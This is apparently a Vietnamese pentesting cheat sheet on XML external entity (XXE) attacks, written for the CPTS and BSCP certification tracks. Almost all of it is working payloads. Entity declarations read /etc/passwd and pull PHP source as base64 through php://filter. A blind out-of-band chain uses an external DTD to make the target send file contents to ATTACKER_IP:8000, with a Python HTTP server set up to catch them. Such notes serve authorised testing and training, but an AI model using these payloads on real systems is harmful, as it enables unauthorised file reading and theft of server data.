---
title: "XXE"
description: "Đọc file qua XML entity, base64 qua PHP filter, blind XXE gửi dữ liệu về máy mình"
track: [cpts, bscp]
phase: [foothold, exfil]
updated: 2026-12-22
---
## Nhận biết

- Request gửi body dạng XML, có phần tử gốc bao toàn bộ nội dung (`<root> ... </root>`).
- Đổi giá trị một phần tử (vd. `<name>`) mà response đổi theo → app in lại phần tử đó, dùng được để đọc kết quả.
- Không thấy giá trị nào được in lại → thử blind XXE (mục cuối).

## Đọc file bằng entity

Khai báo DTD, tạo entity lấy dữ liệu từ resource bên ngoài bằng `SYSTEM`, rồi gọi entity trong phần tử được in ra.

```xml
<!DOCTYPE root [
<!ENTITY test SYSTEM "file:///etc/passwd">
]>
<root>
<name>&test;</name>
<details>x</details>
<date></date>
</root>
```

> DTD (Document Type Definition) là nơi định nghĩa luật / phần mở rộng cho XML.
{: .note}

## Đọc file PHP: chuyển sang base64

Đọc file `.php` mà response trống: nội dung file có ký tự làm vỡ XML. Chuyển output sang base64 bằng PHP filter rồi decode.

```xml
<!DOCTYPE root [
<!ENTITY test SYSTEM "php://filter/convert.base64-encode/resource=/path/to/file.php">
]>
<root>
<name>&test;</name>
</root>
```

```bash
echo 'PD9waHAg...' | base64 -d
```

## Blind XXE: gửi dữ liệu ra ngoài (OOB)

Dùng khi server parse XML nhưng không in gì lại. Cần một file `xxe.dtd` trên máy mình: nó bảo parser của target đọc file, encode base64, rồi gửi request về máy mình với dữ liệu nằm trong tham số `content`.

`xxe.dtd`:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/path/to/file.php">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://ATTACKER_IP:8000/?content=%file;'>">
```

Mở web server cho target tải `xxe.dtd` và nhận dữ liệu gửi về:

```bash
python3 -m http.server 8000
```

Payload gửi trong request:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://ATTACKER_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>
&content;
<name>x</name>
</root>
```

- `%remote` bắt target tải `xxe.dtd` từ máy mình, parser biết thêm `%file` và `%oob`.
- `%oob;` gọi trong `DOCTYPE` để bung ra, tạo entity `content`.
- `&content;` trong body kích hoạt request về máy mình, dữ liệu nằm trong `?content=`. Lấy chuỗi đó decode base64.
